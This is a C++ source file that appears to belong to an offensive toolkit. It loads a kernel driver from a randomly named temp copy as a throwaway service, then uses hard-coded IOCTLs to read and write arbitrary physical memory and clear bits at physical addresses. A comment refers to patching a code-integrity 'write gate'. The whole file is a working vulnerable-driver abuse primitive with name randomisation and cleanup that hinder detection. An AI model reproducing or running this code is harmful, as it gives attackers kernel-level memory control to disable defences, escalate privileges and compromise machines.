#define _CRT_RAND_S
#include <stdlib.h>
#include "tb/directio.h"

#include <cstdlib>
#include <cstring>

#include <winsvc.h>


namespace tb {
namespace {

constexpr DWORD kIoctlMap = 0x8011E044;
constexpr DWORD kIoctlUnmap = 0x8011E048;

constexpr uint64_t kPageMask = ~0xFFFull;

std::wstring random_stem(size_t chars) {
    static const wchar_t alphabet[] = L"abcdefghijklmnopqrstuvwxyz0123456789";
    wchar_t buffer[32] = {};
    if (chars > 24) chars = 24;
    for (size_t i = 0; i < chars; ++i) {
        unsigned int value = 0;
        rand_s(&value);
        buffer[i] = alphabet[value % (sizeof(alphabet) / sizeof(alphabet[0]) - 1)];
    }
    return std::wstring(buffer);
}

} // namespace

DirectIo::~DirectIo() {
    if (device_ != INVALID_HANDLE_VALUE) CloseHandle(device_);
}

bool DirectIo::Load(const std::wstring& image_path) {
    if (device_ != INVALID_HANDLE_VALUE) return true;
    if (GetFileAttributesW(image_path.c_str()) == INVALID_FILE_ATTRIBUTES) return false;

    service_ = random_stem(8);

    // Load from a throwaway copy. Patching the write gate dirties the image's
    // cached pages, which makes CI reject the original path on the next load.
    wchar_t temp[MAX_PATH] = {};
    if (!GetTempPathW(MAX_PATH, temp)) return false;
    module_name_ = random_stem(8) + L".sys";
    std::wstring staged = std::wstring(temp) + module_name_;
    if (!CopyFileW(image_path.c_str(), staged.c_str(), FALSE)) return false;

    SC_HANDLE manager = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CREATE_SERVICE);
    if (!manager) {
        DeleteFileW(staged.c_str());
        return false;
    }

    std::wstring nt_path = L"\\??\\" + staged;
    SC_HANDLE service = CreateServiceW(
        manager, service_.c_str(), service_.c_str(), SERVICE_START | SERVICE_STOP | DELETE,
        SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE, nt_path.c_str(),
        nullptr, nullptr, nullptr, nullptr, nullptr);
    if (!service) {
        CloseServiceHandle(manager);
        DeleteFileW(staged.c_str());
        return false;
    }

    bool started = StartServiceW(service, 0, nullptr) != FALSE ||
                   GetLastError() == ERROR_SERVICE_ALREADY_RUNNING;
    CloseServiceHandle(service);
    CloseServiceHandle(manager);
    DeleteFileW(staged.c_str());
    if (!started) return false;

    std::wstring path = L"\\\\.\\" + service_;
    device_ = CreateFileW(path.c_str(), GENERIC_READ | GENERIC_WRITE,
                          FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    return device_ != INVALID_HANDLE_VALUE;
}

bool DirectIo::Attach(const std::wstring& service_name) {
    service_ = service_name;
    std::wstring path = L"\\\\.\\" + service_;
    device_ = CreateFileW(path.c_str(), GENERIC_READ | GENERIC_WRITE,
                          FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    return device_ != INVALID_HANDLE_VALUE;
}

bool DirectIo::Stop() {
    if (device_ != INVALID_HANDLE_VALUE) {
        CloseHandle(device_);
        device_ = INVALID_HANDLE_VALUE;
    }
    if (service_.empty()) return true;

    SC_HANDLE manager = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!manager) return false;
    SC_HANDLE service = OpenServiceW(manager, service_.c_str(), SERVICE_STOP | DELETE);
    bool ok = true;
    if (service) {
        SERVICE_STATUS status = {};
        ControlService(service, SERVICE_CONTROL_STOP, &status);
        ok = DeleteService(service) != FALSE;
        CloseServiceHandle(service);
    }
    CloseServiceHandle(manager);
    return ok;
}

void* DirectIo::Map(uint64_t physical_address, Request& request, bool writeable) {
    if (device_ == INVALID_HANDLE_VALUE) return nullptr;

    std::memset(&request, 0, sizeof(request));
    request.size = 0x1000;
    request.physical = physical_address & kPageMask;
    request.writeable = writeable ? 1 : 0;

    Request response = request;
    DWORD returned = 0;
    if (!DeviceIoControl(device_, kIoctlMap, &request, sizeof(request), &response, sizeof(response),
                         &returned, nullptr))
        return nullptr;
    if (!response.mapped_va) return nullptr;

    request = response;
    return reinterpret_cast<void*>(response.mapped_va);
}

bool DirectIo::Unmap(Request& request) {
    if (device_ == INVALID_HANDLE_VALUE) return false;
    Request response = request;
    DWORD returned = 0;
    return DeviceIoControl(device_, kIoctlUnmap, &request, sizeof(request), &response,
                           sizeof(response), &returned, nullptr) != FALSE;
}

bool DirectIo::BitClear(uint64_t physical_address, uint8_t bit) {
    if (device_ == INVALID_HANDLE_VALUE) return false;
    #pragma pack(push, 1)
    struct Payload {
        uint64_t physical;
        uint8_t bit;
    } request = {physical_address, bit};
    #pragma pack(pop)
    DWORD returned = 0;
    return DeviceIoControl(device_, 0x8011E0A0, &request, sizeof(request), nullptr, 0, &returned,
                           nullptr) != FALSE;
}

bool DirectIo::Read(uint64_t physical_address, void* dst, uint32_t length) {
    uint8_t* out = static_cast<uint8_t*>(dst);
    while (length) {
        uint32_t offset = (uint32_t)(physical_address & 0xFFF);
        uint32_t chunk = length > 0x1000 - offset ? 0x1000 - offset : length;
        Request request = {};
        void* view = Map(physical_address, request);
        if (!view) return false;
        std::memcpy(out, static_cast<uint8_t*>(view) + offset, chunk);
        Unmap(request);
        physical_address += chunk;
        out += chunk;
        length -= chunk;
    }
    return true;
}

bool DirectIo::Write(uint64_t physical_address, const void* src, uint32_t length) {
    const uint8_t* in = static_cast<const uint8_t*>(src);
    while (length) {
        uint32_t offset = (uint32_t)(physical_address & 0xFFF);
        uint32_t chunk = length > 0x1000 - offset ? 0x1000 - offset : length;
        Request request = {};
        void* view = Map(physical_address, request, true);
        if (!view) return false;
        std::memcpy(static_cast<uint8_t*>(view) + offset, in, chunk);
        Unmap(request);
        physical_address += chunk;
        in += chunk;
        length -= chunk;
    }
    return true;
}

} // namespace tb






